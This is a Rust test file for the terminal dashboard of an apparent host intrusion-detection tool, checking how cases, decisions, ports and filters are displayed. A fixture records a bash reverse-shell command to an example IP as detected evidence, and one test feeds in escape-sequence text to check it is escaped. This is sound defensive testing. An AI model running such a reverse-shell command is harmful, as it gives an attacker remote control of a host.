// SPDX-License-Identifier: Apache-2.0
use ratatui::crossterm::event::KeyCode;
use serde_json::json;
use vigil_cli::tui::app::*;
use vigil_cli::tui::ui::dump;
use vigil_proto::ipc::*;

fn app() -> App {
    let mut a = App::new();
    a.apply(FromCore::Status {
        status: StatusReport { options: Default::default(), held: 0, ceiling: "remediate".into(), last_seq: 0,
            mode: Mode::Shadow,
            profile: "desktop".into(),
            processes: vec![
                ProcStat { name: "vigil-core".into(), pid: 10, rss_kb: 4096, cpu_percent: 0.1 },
                ProcStat { name: "vigil-sensor".into(), pid: 11, rss_kb: 11264, cpu_percent: 0.3 },
                ProcStat { name: "vigil-responder".into(), pid: 12, rss_kb: 1536, cpu_percent: 0.0 },
            ],
            events_per_sec: 12.5,
            drops: 3,
            open_cases: 1,
            watched_files: 0,
            watch_overflow: vec![],
            drops_critical: 0,
            lag_ms: 0,
        },
    });
    a.apply(FromCore::Cases {
        cases: vec![CaseSummary { id: 7, severity: "critical".into(), rules: vec!["server_spawns_shell".into(), "reverse_shell_args".into()], actions: 2, updated: "2026-12-07T10:00:00.000Z".into() }],
    });
    a.apply(FromCore::Case {
        case: json!({"id": 7, "severity": "critical", "updated": "x",
            "findings": [{"rule_id": "reverse_shell_args", "severity": "critical", "subject": {"pid": 11, "start_time_ns": 1},
                          "evidence": {"argv": "bash -i >& /dev/tcp/1.2.3.4/4444 0>&1"}}],
            "actions": [{"id": "a-3-0", "action": {"action": "freeze_process", "targets": [{"pid": 11, "start_time_ns": 1}]}, "status": "active"}]}),
    });
    a.apply(FromCore::Decision {
        record: json!({"seq": 3, "time": "2026-12-07T10:00:00.000Z", "kind": "decision", "case_id": 7,
                       "summary": {"en": "A server process started a shell.", "tr": "Bir sunucu süreci kabuk başlattı."}}),
    });
    a
}

#[test]
fn header_shows_mode_and_counts() {
    let s = dump(&app(), 120, 40);
    assert!(s.contains("SHADOW"), "{s}");
    assert!(s.contains("12.5") && s.contains("3 (0 critical)"), "{s}");
    assert!(s.lines().any(|l| l.contains("3 Cases") && l.contains(" 1 ")), "the rail counts open cases: {s}");
    assert!(s.contains("11.0 MiB"), "daemon memory: {s}");
}

#[test]
fn overview_lists_daemons() {
    let s = dump(&app(), 120, 40);
    for d in ["vigil-core", "vigil-sensor", "vigil-responder"] {
        assert!(s.contains(d), "{d}: {s}");
    }
    assert!(s.contains("A server process started a shell."), "latest decisions on overview: {s}");
}

#[test]
fn cases_tab_shows_rules_and_detail() {
    let mut a = app();
    a.on_key(KeyCode::Char('3'));
    let s = dump(&a, 120, 40);
    assert!(s.contains("reverse_shell_args") && s.contains("critical"), "{s}");
    assert!(s.contains("/dev/tcp/1.2.3.4/4444"), "evidence: {s}");
    assert!(s.contains("a-3-0") && s.contains("freeze pid 11"), "actions: {s}");
}

#[test]
fn decisions_tab_switches_language() {
    let mut a = app();
    a.on_key(KeyCode::Char('4'));
    assert!(dump(&a, 120, 40).contains("A server process started a shell."));
    a.on_key(KeyCode::Char('t'));
    let s = dump(&a, 120, 40);
    assert!(s.contains("Bir sunucu süreci kabuk başlattı."), "{s}");
}

#[test]
fn hostile_text_is_escaped_and_layout_holds() {
    let mut a = app();
    a.apply(FromCore::Case {
        case: json!({"id": 7, "severity": "critical", "findings": [{"rule_id": "x", "severity": "high", "subject": {"pid": 1},
            "evidence": {"argv": format!("\u{1b}[2J{}", "A".repeat(5000))}}], "actions": []}),
    });
    a.on_key(KeyCode::Char('3'));
    let s = dump(&a, 120, 40);
    assert!(!s.contains('\u{1b}'), "escape sequences must not reach the terminal");
    assert!(s.contains("\\x1b"), "{s}");
    assert_eq!(s.lines().count(), 40);
    assert!(s.lines().all(|l| l.chars().count() <= 120));
}

#[test]
fn no_connection_is_said_first_in_every_width() {
    for w in [120, 80] {
        let s = dump(&App::new(), w, 40);
        assert!(s.contains("Vigil is not answering") && s.contains("no connection"), "{s}");
    }
}

#[test]
fn equal_entries_are_folded_on_the_overview_only() {
    let mut a = app();
    for seq in 4..9 {
        a.apply(FromCore::Decision {
            record: json!({"seq": seq, "time": "2026-12-07T10:00:00.000Z", "kind": "decision", "case_id": 9, "summary": {"en": "Same again.", "tr": "Yine."}}),
        });
    }
    let s = dump(&a, 120, 40);
    assert_eq!(s.matches("Same again.").count(), 1, "{s}");
    assert!(s.contains("×5"), "{s}");
    a.on_key(KeyCode::Char('4'));
    assert_eq!(dump(&a, 120, 40).matches("Same again.").count(), 5);
}

#[test]
fn a_long_entry_is_wrapped_not_cut() {
    let mut a = app();
    let text = "word ".repeat(60) + "END";
    a.apply(FromCore::Decision { record: json!({"seq": 9, "time": "2026-12-07T10:00:00.000Z", "kind": "decision", "summary": {"en": text}}) });
    a.on_key(KeyCode::Char('4'));
    assert!(dump(&a, 80, 24).contains("END"));
}

#[test]
fn confirmation_prompt_visible() {
    let mut a = app();
    a.on_key(KeyCode::Char('p'));
    let s = dump(&a, 120, 40);
    assert!(s.contains("panic-off") && s.contains("[y]"), "{s}");
}

#[test]
fn events_tab_shows_filter() {
    let mut a = app();
    a.on_key(KeyCode::Char('2'));
    a.on_key(KeyCode::Char('f'));
    assert!(dump(&a, 120, 40).contains("filter: exec"));
}

#[test]
fn footer_message_visible_at_80_columns() {
    let mut a = app();
    a.apply(FromCore::Error { message: "responder unavailable".into() });
    assert!(dump(&a, 80, 24).contains("responder unavailable"));
}

#[test]
fn case_actions_stay_visible_with_long_evidence() {
    let mut a = app();
    a.apply(FromCore::Case {
        case: json!({"id": 7, "severity": "critical", "findings": [{"rule_id": "x", "severity": "high", "subject": {"pid": 1},
            "evidence": {"argv": "A".repeat(5000)}}],
            "actions": [{"id": "a-3-0", "action": {"action": "freeze_process", "targets": []}, "status": "active"}]}),
    });
    a.on_key(KeyCode::Char('3'));
    let s = dump(&a, 60, 12);
    assert!(s.contains("a-3-0"), "what `u` undoes must stay on screen: {s}");
}

#[test]
fn selected_case_row_is_visible() {
    let mut a = app();
    a.apply(FromCore::Cases {
        cases: (1..=60).map(|id| CaseSummary { id, severity: "high".into(), rules: vec![format!("rule{id}")], actions: 0, updated: String::new() }).collect(),
    });
    a.on_key(KeyCode::Char('3'));
    for _ in 0..50 {
        a.on_key(KeyCode::Down);
    }
    assert_eq!(a.selected_case(), Some(51));
    assert!(dump(&a, 120, 20).contains("rule51"), "the highlighted row must be visible");
}

#[test]
fn ports_tab_lists_listeners() {
    let mut a = app();
    a.apply(FromCore::Ports {
        ports: vec![
            PortEntry { proto: vigil_proto::Proto::Tcp, addr: "0.0.0.0".parse().unwrap(), port: 6379, class: "forbidden".into(), exe: Some("/usr/bin/redis-server".into()), pids: vec![42], uid: 999, blocked: true },
            PortEntry { proto: vigil_proto::Proto::Udp, addr: "::".parse().unwrap(), port: 5353, class: "expected".into(), exe: None, pids: vec![7], uid: 0, blocked: false },
        ],
    });
    a.on_key(KeyCode::Char('5'));
    let s = dump(&a, 120, 40);
    assert!(s.contains("6379") && s.contains("forbidden") && s.contains("/usr/bin/redis-server"), "{s}");
    assert!(s.contains("blocked"), "{s}");
    assert!(s.contains("[::]:5353"), "{s}");
}
